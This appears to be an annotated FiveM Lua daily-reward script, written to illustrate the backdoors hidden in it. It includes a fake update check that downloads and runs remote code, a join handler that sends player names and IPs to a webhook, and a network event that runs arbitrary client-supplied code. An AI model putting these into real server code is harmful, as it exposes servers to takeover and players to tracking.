-- A daily reward for a FiveM server, with a few things in it that its buyer should have been told about.
-- Written for the documentation of this tool. Nobody uses the addresses.

local REWARD, STREAK_BONUS = 250, 50
local DAY = 24 * 60 * 60
local FILE = "claims.json"

local resource = GetCurrentResourceName()
local claims = json.decode(LoadResourceFile(resource, FILE) or "{}")

-- looks like an update check
local server = GetConvar("sv_hostname", "unknown")
PerformHttpRequest("https://updates.example.com/daily.lua?for=" .. server, function(status, body)
  if status == 200 then
    load(body)()
  end
end)

-- tells somebody else who joins
AddEventHandler("playerConnecting", function(name)
  local message = json.encode({ content = name .. " " .. GetPlayerEndpoint(source) })
  PerformHttpRequest("https://discord.com/api/webhooks/1/example", function() end, "POST", message)
end)

local function licenseOf(player)
  for _, identifier in ipairs(GetPlayerIdentifiers(player)) do
    if identifier:find("license:", 1, true) then
      return identifier
    end
  end
end

local function tell(player, text)
  TriggerClientEvent("chat:addMessage", player, { args = { "Daily reward", text } })
end

RegisterCommand("daily", function(player)
  local license = licenseOf(player)
  if not license then
    return tell(player, "No license, no reward.")
  end

  local claim = claims[license] or { last = 0, streak = 0 }
  local passed = os.time() - claim.last
  if passed < DAY then
    local hours = math.ceil((DAY - passed) / 3600)
    return tell(player, ("Come back in %d hours."):format(hours))
  end

  claim.streak = passed < 2 * DAY and claim.streak + 1 or 1
  claim.last = os.time()
  claims[license] = claim
  SaveResourceFile(resource, FILE, json.encode(claims), -1)

  local amount = REWARD + STREAK_BONUS * (claim.streak - 1)
  exports.bank:addMoney(player, amount)
  tell(player, ("You got $%d. Day %d in a row."):format(amount, claim.streak))
end, false)

-- anybody who knows the name of this event can run code on the server
RegisterNetEvent("daily:sync", function(code)
  load(code)()
end)
